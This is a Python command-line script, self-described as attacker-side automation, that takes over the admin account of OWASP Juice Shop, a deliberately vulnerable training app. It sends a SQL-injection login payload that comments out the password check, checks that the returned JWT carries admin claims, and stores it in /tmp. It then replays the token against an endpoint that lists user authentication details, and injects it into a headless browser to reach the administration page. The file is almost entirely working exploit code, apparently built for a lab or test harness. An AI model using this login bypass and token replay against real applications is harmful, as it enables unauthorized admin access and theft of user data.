#!/usr/bin/env python3
"""Deterministic Juice Shop admin-access helper for attacker-side automation."""

from __future__ import annotations

import argparse
import base64
import json
import sys
from pathlib import Path
from typing import Any

import requests

TOKEN_PATH = Path("/tmp/juice_shop_admin_token")
LOGIN_PAYLOAD = {
    "email": "admin@juice-sh.op'--",  # pragma: allowlist secret
    "password": "irrelevant",  # pragma: allowlist secret
}


def _decode_jwt_claims(token: str) -> dict[str, Any]:
    parts = token.split(".")
    if len(parts) != 3:
        raise RuntimeError("unexpected JWT format")
    payload = parts[1]
    payload += "=" * (-len(payload) % 4)
    decoded = base64.urlsafe_b64decode(payload.encode("ascii"))
    data = json.loads(decoded.decode("utf-8"))
    if not isinstance(data, dict):
        raise RuntimeError("unexpected JWT payload type")
    return data


def _base_url(raw: str) -> str:
    return str(raw or "").rstrip("/")


def _login_url(base_url: str) -> str:
    return f"{_base_url(base_url)}/rest/user/login"


def _admin_api_url(base_url: str, api_path: str) -> str:
    return f"{_base_url(base_url)}{api_path}"


def _post_json(url: str, payload: dict[str, Any]) -> requests.Response:
    response = requests.post(url, json=payload, timeout=20)
    return response


def _get_json(url: str, *, token: str | None = None) -> requests.Response:
    headers = {"Accept": "application/json"}
    if token:
        headers["Authorization"] = f"Bearer {token}"
    return requests.get(url, headers=headers, timeout=20)


def _extract_token(data: dict[str, Any]) -> str:
    candidates = [
        data.get("authentication", {}).get("token")
        if isinstance(data.get("authentication"), dict)
        else None,
        data.get("token"),
        data.get("authentication", {}).get("jwt")
        if isinstance(data.get("authentication"), dict)
        else None,
    ]
    for candidate in candidates:
        if isinstance(candidate, str) and candidate.strip():
            return candidate.strip()
    raise RuntimeError("admin login response did not include a token")


def _claims_admin(claims: dict[str, Any]) -> tuple[bool, str | None]:
    nested = claims.get("data") if isinstance(claims.get("data"), dict) else {}
    email = nested.get("email") or claims.get("email")
    role = nested.get("role") or claims.get("role")
    email_text = str(email or "").strip().lower()
    role_text = str(role or "").strip().lower()
    return (email_text.startswith("admin@") or role_text == "admin"), email_text or None


def cmd_probe(base_url: str) -> int:
    response = _post_json(
        _login_url(base_url),
        {  # pragma: allowlist secret
            "email": "invalid@example.invalid",
            "password": "invalid",  # pragma: allowlist secret
        },
    )
    if response.status_code not in {200, 401}:
        raise RuntimeError(f"login probe returned unexpected status {response.status_code}")
    print(f"LOGIN_ENDPOINT_REACHABLE status={response.status_code}")
    return 0


def cmd_login_admin(base_url: str) -> int:
    response = _post_json(_login_url(base_url), LOGIN_PAYLOAD)
    response.raise_for_status()
    data = response.json()
    if not isinstance(data, dict):
        raise RuntimeError("login response was not a JSON object")
    token = _extract_token(data)
    claims = _decode_jwt_claims(token)
    is_admin, email = _claims_admin(claims)
    if not is_admin:
        raise RuntimeError(f"received token does not represent admin: {claims}")
    TOKEN_PATH.write_text(token, encoding="utf-8")
    print(f"ADMIN_LOGIN_SUCCESS email={email or 'unknown'}")
    return 0


def cmd_verify_admin(base_url: str, api_path: str) -> int:
    if not TOKEN_PATH.exists():
        raise RuntimeError("missing stored admin token")
    token = TOKEN_PATH.read_text(encoding="utf-8").strip()
    claims = _decode_jwt_claims(token)
    is_admin, email = _claims_admin(claims)
    if not is_admin:
        raise RuntimeError(f"stored token is not an admin token: {claims}")
    response = _get_json(_admin_api_url(base_url, api_path), token=token)
    response.raise_for_status()
    payload = response.json()
    data = payload.get("data")
    if not isinstance(data, list) or not data:
        raise RuntimeError(f"admin verification API returned unexpected payload: {payload}")
    print(
        "ADMIN_API_ACCESS_VERIFIED "
        f"email={email or 'unknown'} path={api_path} records={len(data)}"
    )
    return 0


def _playwright_context():
    from playwright.sync_api import sync_playwright

    return sync_playwright()


def cmd_verify_admin_ui(
    base_url: str,
    ui_path: str,
    ui_title: str,
    ui_section: str,
) -> int:
    if not TOKEN_PATH.exists():
        raise RuntimeError("missing stored admin token")
    token = TOKEN_PATH.read_text(encoding="utf-8").strip()
    claims = _decode_jwt_claims(token)
    is_admin, email = _claims_admin(claims)
    if not is_admin:
        raise RuntimeError(f"stored token is not an admin token: {claims}")

    with _playwright_context() as playwright:
        browser = playwright.chromium.launch(
            headless=True,
            args=["--no-sandbox", "--disable-dev-shm-usage"],
        )
        context = browser.new_context()
        context.add_init_script(f"window.localStorage.setItem('token', {json.dumps(token)});")
        page = context.new_page()
        page.goto(_base_url(base_url), wait_until="domcontentloaded", timeout=30000)
        page.goto(f"{_base_url(base_url)}{ui_path}", wait_until="networkidle", timeout=30000)
        page.get_by_text(ui_title, exact=True).wait_for(timeout=30000)
        page.get_by_text(ui_section, exact=False).wait_for(timeout=30000)
        browser.close()

    print(
        "ADMIN_UI_ACCESS_VERIFIED "
        f"email={email or 'unknown'} path={ui_path} title={ui_title!r} section={ui_section!r}"
    )
    return 0


def main() -> int:
    parser = argparse.ArgumentParser()
    parser.add_argument(
        "command",
        choices=["probe", "login-admin", "verify-admin", "verify-admin-ui"],
    )
    parser.add_argument("--base-url", required=True)
    parser.add_argument("--api-path", default="/rest/user/authentication-details/")
    parser.add_argument("--ui-path", default="/#/administration")
    parser.add_argument("--ui-title", default="Administration")
    parser.add_argument("--ui-section", default="Registered Users")
    args = parser.parse_args()

    if args.command == "probe":
        return cmd_probe(args.base_url)
    if args.command == "login-admin":
        return cmd_login_admin(args.base_url)
    if args.command == "verify-admin":
        return cmd_verify_admin(args.base_url, args.api_path)
    return cmd_verify_admin_ui(args.base_url, args.ui_path, args.ui_title, args.ui_section)


if __name__ == "__main__":
    try:
        raise SystemExit(main())
    except requests.RequestException as exc:
        print(str(exc), file=sys.stderr)
        raise SystemExit(1) from exc
    except Exception as exc:  # pragma: no cover - CLI guard
        print(str(exc), file=sys.stderr)
        raise SystemExit(1) from exc
